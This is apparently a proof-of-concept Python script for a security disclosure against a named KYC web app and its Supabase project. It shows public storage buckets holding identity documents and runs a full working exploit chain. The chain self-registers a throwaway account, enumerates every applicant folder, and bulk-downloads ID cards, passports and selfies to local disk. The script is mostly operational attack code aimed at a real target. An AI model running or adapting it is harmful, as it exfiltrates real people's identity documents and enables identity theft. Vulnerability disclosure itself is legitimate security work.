#!/usr/bin/env python3
"""
PoC — khalti-kyc.vercel.app / <project>.supabase.co
Finding 1 (CRITICAL, CWE-200): KYC identity documents live in PUBLIC Supabase
Storage buckets and are downloadable with no credentials at all.

Finding 2 (HIGH, CWE-639): the same buckets are enumerable by any self-registered
account, so the document paths needed for finding 1 are not secret either.

Chain demonstrated here:
  0. unauth download of an already-known object path  -> proves the bucket is public
  1. self-register a throwaway account (no email/phone verification) -> proves the
     attacker needs nothing but a POST, no waiting, no identity check
  2. POST /storage/v1/object/list/<bucket> with prefix ""             -> every
     applicant's UUID folder
  3. list each folder                                                 -> filenames
  4. GET the public URL of each object                                -> documents

Evidence written to evidence/ ; no document contents are printed to stdout, only
sizes, hashes and HTTP metadata.
"""
import hashlib
import json
import os
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

PROJECT = "mprsanwpuxtiwklvftfg"
BASE = f"https://{PROJECT}.supabase.co"
ANON = open("recon/keys/anon.jwt").read().strip()
OUT = "evidence"
os.makedirs(OUT, exist_ok=True)
BUCKETS = ["kyc-id-front", "kyc-id-back", "kyc-passports", "kyc-selfies"]


def http(url, method="GET", headers=None, body=None, save=None, timeout=45):
    req = urllib.request.Request(url, method=method, data=body)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            data = r.read()
            meta = {"status": r.status, "bytes": len(data),
                    "content_type": r.headers.get("Content-Type"),
                    "content_disposition": r.headers.get("Content-Disposition"),
                    "xff": r.headers.get("X-Content-Type-Options")}
    except urllib.error.HTTPError as e:
        data = e.read()
        meta = {"status": e.code, "bytes": len(data),
                "content_type": e.headers.get("Content-Type")}
    except Exception as e:
        return {"status": None, "bytes": 0, "error": str(e)}, b""
    if save:
        with open(save, "wb") as f:
            f.write(data)
        meta["sha256"] = hashlib.sha256(data).hexdigest()
    return meta, data


def step(n, title):
    print(f"\n[{n}] {title}")
    print("-" * 78)


manifest = {"target": BASE, "attacker_preconditions": "none beyond internet access "
            "(step 2+ needs one throwaway account, created in step 1)",
            "buckets": {}}

# --------------------------------------------------------------------------
step(0, "ZERO-CREDENTIAL DOWNLOAD — no account, no apikey, no cookies, no token")
known = ("kyc-selfies/3fe03cfe-326c-4577-a013-881668a0c042/1782715147190-image.jpg")
url = f"{BASE}/storage/v1/object/public/{known}"
meta, _ = http(url, save=f"{OUT}/step0-anon-selfie.jpg")
print(f"GET {url}")
print(f"  (request carried NO headers other than the implicit ones)")
for k in ("status", "bytes", "content_type", "content_disposition", "xff", "sha256"):
    if k in meta:
        print(f"  {k:22} {meta[k]}")
print(f"  file saved           {OUT}/step0-anon-selfie.jpg")
manifest["step0_zero_credential"] = {"url": url, **meta}

# --------------------------------------------------------------------------
step(1, "SELF-REGISTRATION — a fresh attacker identity, issued instantly")
email = f"poc.attacker.{int(time.time())}@example.com"
pw = "PoC-Throwaway-Pass-2026"
body = json.dumps({"email": email, "password": pw}).encode()
hdr = {"apikey": ANON, "Content-Type": "application/json"}
meta, raw = http(f"{BASE}/auth/v1/signup", "POST", hdr, body)
j = json.loads(raw or b"{}")
jwt = j.get("access_token", "")
uid = (j.get("user") or {}).get("id", "")
print(f"POST /auth/v1/signup  {email}")
print(f"  status               {meta['status']}")
print(f"  access_token issued  {bool(jwt)}   (no email confirmation, no phone OTP)")
print(f"  attacker user id     {uid}")
manifest["step1_account"] = {"email": email, "user_id": uid,
                             "session_issued": bool(jwt),
                             "email_confirmed": bool((j.get("user") or {}).get("email_confirmed_at"))}

auth = {"apikey": ANON, "Authorization": f"Bearer {jwt}", "Content-Type": "application/json"}

# --------------------------------------------------------------------------
step(2, "ENUMERATE — list every applicant folder in every bucket")
folders = {}
for b in BUCKETS:
    meta, raw = http(f"{BASE}/storage/v1/object/list/{b}", "POST", auth,
                     json.dumps({"prefix": "", "limit": 1000}).encode())
    entries = json.loads(raw or b"[]")
    names = [e["name"] for e in entries if e.get("name")]
    folders[b] = names
    print(f"  {b:16} status={meta['status']}  entries={len(names):3}")
manifest["step2_folders"] = {b: len(v) for b, v in folders.items()}
all_folders = sorted({n for v in folders.values() for n in v})
print(f"  distinct user folders exposed: {len(all_folders)}")
manifest["distinct_user_folders"] = len(all_folders)

# --------------------------------------------------------------------------
step(3, "LIST + DOWNLOAD — every document of every applicant")
total_docs = 0
total_bytes = 0
downloaded = {b: [] for b in BUCKETS}
for b in BUCKETS:
    for folder in folders[b]:
        meta, raw = http(f"{BASE}/storage/v1/object/list/{b}", "POST", auth,
                         json.dumps({"prefix": folder + "/", "limit": 100}).encode())
        for e in json.loads(raw or b"[]"):
            name = e.get("name")
            if not name:
                continue
            total_docs += 1
            pub = f"{BASE}/storage/v1/object/public/{b}/{folder}/{urllib.parse.quote(name)}"
            safe = f"{folder[:8]}_{b}_{name}"[:120].replace("/", "_")
            m2, _ = http(pub, save=f"{OUT}/{safe}")   # NOTE: no auth headers
            total_bytes += m2.get("bytes", 0)
            downloaded[b].append({"user_folder": folder, "name": name,
                                  "http_status": m2.get("status"),
                                  "bytes": m2.get("bytes"),
                                  "sha256": m2.get("sha256"),
                                  "public_url_requires_auth": False})
            print(f"  [{m2.get('status')}] {b:14} {folder[:8]}… {m2.get('bytes', 0):>9} B  {name[:52]}")
manifest["step3_documents"] = downloaded
manifest["totals"] = {"documents": total_docs, "bytes": total_bytes,
                      "buckets": len(BUCKETS), "applicant_folders": len(all_folders)}

# --------------------------------------------------------------------------
step(4, "RESULT")
print(f"  documents retrieved with the attacker account : {total_docs}")
print(f"  distinct applicants whose folder was enumerated: {len(all_folders)}")
print(f"  bytes pulled over the wire                    : {total_bytes:,}")
print(f"  credentials required for any individual file   : none")
print(f"  evidence directory                             : {OUT}/")

with open(f"{OUT}/manifest.json", "w") as f:
    json.dump(manifest, f, indent=2)
print(f"  manifest                                       : {OUT}/manifest.json")
